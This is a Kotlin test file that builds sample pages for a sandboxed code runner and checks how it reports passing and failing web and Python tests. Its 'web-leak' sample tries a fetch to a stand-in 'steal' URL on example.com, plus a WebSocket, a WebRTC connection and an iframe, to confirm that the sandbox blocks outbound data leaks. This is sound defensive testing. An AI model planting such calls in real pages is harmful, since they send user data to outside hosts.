package io.github.ahmetdurmus1218.jarvis.core.workshop

import kotlinx.serialization.json.buildJsonArray
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.put
import java.io.File
import kotlin.test.Test

/**
 * Writes sample box pages to build/workshop-box/samples.json; tools/workshop-box-check.mjs loads each
 * one in Chromium (with the Pyodide runtime next to it) and checks what the page reports.
 */
class WorkshopBoxSamples {
    private fun web(vararg files: Pair<String, String>) =
        WorkshopProject("s", "Örnek", "örnek", CodeLanguage.WEB, files.map { CodeFile(it.first, it.second) })

    private fun py(vararg files: Pair<String, String>) =
        WorkshopProject("s", "Örnek", "örnek", CodeLanguage.PYTHON, files.map { CodeFile(it.first, it.second) })

    private val counterHtml = """
        <!doctype html><html lang="tr"><head><title>Sayaç</title><link rel="stylesheet" href="style.css"></head>
        <body><h1 id="n">0</h1><button id="up">Artır</button><input id="ad"><p id="selam"></p>
        <script src="app.js"></script></body></html>
    """.trimIndent()
    private val counterCss = "body{background:#0E0F11;color:#fff} /* </style> must not break */"
    private val counterJs = """
        let n = 0;
        document.getElementById('up').addEventListener('click', () => { n++; document.getElementById('n').textContent = n; });
        document.getElementById('ad').addEventListener('input', e => { document.getElementById('selam').textContent = 'Merhaba ' + e.target.value; });
        const s = "</script>"; console.log('başladı', s.length);
    """.trimIndent()

    // A game with a timer, like the snake the phone wrote: its clock moves only when a test moves it.
    private val gameHtml = """
        <!doctype html><html lang="tr"><head><title>Oyun</title></head>
        <body><p id="durum">Başlamak için butona basın.</p><p id="skor">0</p><button id="basla">Başla</button>
        <script src="app.js"></script></body></html>
    """.trimIndent()
    private val gameJs = """
        let skor = 0, dongu = null;
        document.getElementById('basla').addEventListener('click', () => {
          document.getElementById('durum').textContent = 'Oyun devam ediyor...';
          if (!dongu) dongu = setInterval(() => { skor++; document.getElementById('skor').textContent = skor; }, 100);
        });
    """.trimIndent()
    private val gameTests = """
        test('Oyun başlar', () => { click('#basla'); expect(text('#durum')).toBe('Oyun devam ediyor...'); });
        test('Başlangıç durumu', () => { expect(text('#durum')).toBe('Başlamak için butona basın.'); expect(text('#skor')).toBe('0'); });
        test('Skor saatle artar', () => { click('#basla'); advance(1000); expect(Number(text('#skor'))).toBeGreaterThanOrEqual(10); expect(Number(text('#skor'))).not.toBeLessThan(10); });
        test('Beklerken saat ilerler', async () => { click('#basla'); const once = Number(text('#skor')); await new Promise(r => setTimeout(r, 300)); expect(Number(text('#skor'))).toBeGreaterThan(once); });
    """.trimIndent()

    @Test
    fun writeSamples() {
        val samples = listOf(
            Triple("web-pass", web(
                "index.html" to counterHtml, "style.css" to counterCss, "app.js" to counterJs,
                "tests.js" to """
                    test('Başta sıfır', () => { expect(text('#n')).toBe('0'); });
                    test('Artır bir ekler', () => { click('#up'); click('#up'); expect(text('#n')).toBe('2'); });
                    test('İsim yazınca selam verir', async () => { type('#ad', 'Ali'); await wait(10); expect(text('#selam')).toContain('Ali'); });
                    test('Stil satır içine alındı', () => { expect(getComputedStyle(document.body).color).toBe('rgb(255, 255, 255)'); });
                    test('Depo testte boş ve ayrı', () => { expect(localStorage.length).toBe(0); localStorage.setItem('a', '1'); expect(localStorage.getItem('a')).toBe('1'); expect(sessionStorage.getItem('a')).toBe(null); });
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-fail", web(
                "index.html" to counterHtml, "style.css" to counterCss,
                "app.js" to counterJs + "\nundefinedFunction();",
                "tests.js" to """
                    test('Artır bir ekler', () => { click('#up'); expect(text('#n')).toBe('5'); });
                    test('Olmayan düğme', () => { click('#yok'); });
                    test('Asenkron hata', async () => { await wait(5); throw new Error('patladı'); });
                    test('Sonsuz bekleme', () => new Promise(() => {}));
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-leak", web(
                "index.html" to """<html><body><img src="https://example.com/x.png"><script>
                    fetch('https://example.com/steal?d=1').catch(e => {});
                    try { new WebSocket('wss://example.com'); } catch (e) {}
                    try { new RTCPeerConnection(); } catch (e) { console.log('rtc-blocked'); }
                    const f = document.createElement('iframe'); document.body.appendChild(f); console.log('iframe-' + (f.contentWindow === null));
                </script></body></html>""".trimIndent(),
                "tests.js" to "test('a', () => {});",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-game", web("index.html" to gameHtml, "app.js" to gameJs, "tests.js" to gameTests), WorkshopBox.Mode.CHECK),
            Triple("web-own-expect", web(
                "index.html" to counterHtml, "app.js" to counterJs,
                "tests.js" to """
                    function expect(v) { return { toBe(x) { if (v !== x) console.error('❌ ' + v); } }; }
                    expect(1).toBe(2);
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-use", web("index.html" to counterHtml, "style.css" to counterCss, "app.js" to counterJs), WorkshopBox.Mode.USE),
            Triple("py-pass", py(
                "main.py" to """
                    def kdv(tutar, oran=20):
                        return round(tutar * (1 + oran / 100), 2)

                    if __name__ == "__main__":
                        print("KDV dahil:", kdv(100))
                        print("Türkçe çıktı: çğıöşü")
                """.trimIndent(),
                "tests.py" to """
                    from main import kdv
                    def test_yirmi():
                        ""${'"'}Yüzde 20 KDV""${'"'}
                        assert kdv(100) == 120
                    def test_on():
                        assert kdv(50, 10) == 55
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("py-fail", py(
                "main.py" to "def topla(a, b):\n    return a - b\n\nif __name__ == '__main__':\n    print(topla(2, 2))\n    1/0\n",
                "tests.py" to "from main import topla\ndef test_topla():\n    assert topla(2, 3) == 5, 'toplama yanlış'\ndef test_hata():\n    raise ValueError('kötü değer')\n",
            ), WorkshopBox.Mode.CHECK),
            Triple("py-syntax", py(
                "main.py" to "print('a'\n",
                "tests.py" to "from main import nothing\ndef test_a():\n    pass\n",
            ), WorkshopBox.Mode.CHECK),
            Triple("py-use", py("main.py" to "for i in range(3):\n    print('Satır', i)\n", "tests.py" to ""), WorkshopBox.Mode.USE),
        )
        val out = buildJsonArray {
            for ((name, project, mode) in samples) add(buildJsonObject {
                put("name", name)
                put("nonce", "nonce-$name")
                put("csp", WorkshopBox.csp(project.language))
                put("html", WorkshopBox.page(project, mode, "nonce-$name"))
            })
            // The game's second test again, alone on a fresh page (what the runner does after a failure).
            val game = samples.first { it.first == "web-game" }.second
            add(buildJsonObject {
                put("name", "web-game-only-1")
                put("nonce", "nonce-web-game-only-1")
                put("csp", WorkshopBox.csp(game.language))
                put("html", WorkshopBox.page(game, WorkshopBox.Mode.CHECK, "nonce-web-game-only-1", only = 1))
            })
        }
        File("build/workshop-box").apply { mkdirs() }.resolve("samples.json").writeText(out.toString())
    }
}
